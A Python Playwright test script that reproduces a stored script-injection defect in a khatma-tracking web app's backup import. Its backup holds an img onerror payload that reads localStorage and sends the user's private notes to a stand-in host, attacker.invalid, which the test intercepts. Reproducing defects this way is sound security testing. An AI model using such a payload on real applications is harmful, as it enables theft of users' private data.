#!/usr/bin/env python3
"""E6-1 - Stored script injection from an imported backup.
Steps (all through the real UI): open the app; Settings; paste a backup text such as one received on WhatsApp in #bText;
press "استعادة من النص الملصق"; confirm "استعادة". One field (mk_khatmas[0].days) holds HTML instead of a number.
Expected: the bad value is refused or shown as text. Defect: the script in it runs on the home screen, at EVERY start.
The payload is harmless: it only counts itself and reads its own origin's storage. The outgoing test request goes to
attacker.invalid and is intercepted by the test. usage: E6-1...py [url ...]   exit text: REPRODUCED / NOT REPRODUCED"""
import json,sys
from playwright.sync_api import sync_playwright
urls=sys.argv[1:] or ['http://localhost:9236']
HTML='30<img src=x onerror="window.__x=(window.__x||0)+1;window.__seen=localStorage.length;fetch(\'https://attacker.invalid/?note=\'+encodeURIComponent(localStorage.getItem(\'mk_notes\')||\'\'))">'
def backup():
    d={'mk_khatmas':json.dumps([{'id':1766900000000,'name':'ختمة رمضان','days':HTML,'start':'2026-12-28','completed':{},'read':[]}],ensure_ascii=False)}
    return json.dumps({'app':'MAMINA-Khatma','version':'2.36.0','exportedAt':'2026-12-27T10:00:00.000Z','data':d},ensure_ascii=False)
with sync_playwright() as p:
    b=p.chromium.launch(executable_path='/usr/bin/google-chrome')
    for url in urls:
        ok=0
        for mode in ('paste','file','paste'):
            c=b.new_context(viewport={'width':390,'height':800},service_workers='block'); out=[]
            def r(route):
                u=route.request.url
                if u.startswith(url): route.continue_()
                else:
                    if 'attacker.invalid' in u: out.append(u)
                    route.abort()
            c.route('**/*',r); pg=c.new_page(); pg.goto(url+'/'); pg.wait_for_timeout(700)
            pg.evaluate("localStorage.setItem('mk_welcomed','1');localStorage.setItem('mk_lock_ask','never');localStorage.setItem('mk_notes',JSON.stringify({'2:20':{x:'private-note',p:5,t:1}}))"); pg.reload(); pg.wait_for_timeout(700)
            pg.evaluate("document.getElementById('btnSettings').click()"); pg.wait_for_timeout(300)
            if mode=='paste':
                pg.evaluate("t=>{document.getElementById('bText').value=t}", 'نسختي الاحتياطية من ختمة مامين:\n'+backup()+'\nبالتوفيق'); pg.evaluate("document.getElementById('bImport').click()")
            else: pg.set_input_files('#bFile',{'name':'MAMINA-Khatma-sauvegarde.json','mimeType':'application/json','buffer':backup().encode()})
            pg.wait_for_timeout(400); dlg=pg.evaluate("document.getElementById('mBody').innerText"); pg.evaluate("document.getElementById('cYes').click()"); pg.wait_for_timeout(2500)
            runs=[pg.evaluate('window.__x||0')]
            for _ in range(2): pg.reload(); pg.wait_for_timeout(1200); runs.append(pg.evaluate('window.__x||0'))
            hit=all(runs); ok+=hit; print(url,mode,'| dialog:',dlg.split('\n')[0][:90],'| executions after import, reload 1, reload 2:',runs,'| intercepted requests carrying the note:',sum('private-note' in x for x in out)); c.close()
        print(url,'REPRODUCED' if ok==3 else 'NOT REPRODUCED',f'({ok}/3)')
    b.close()
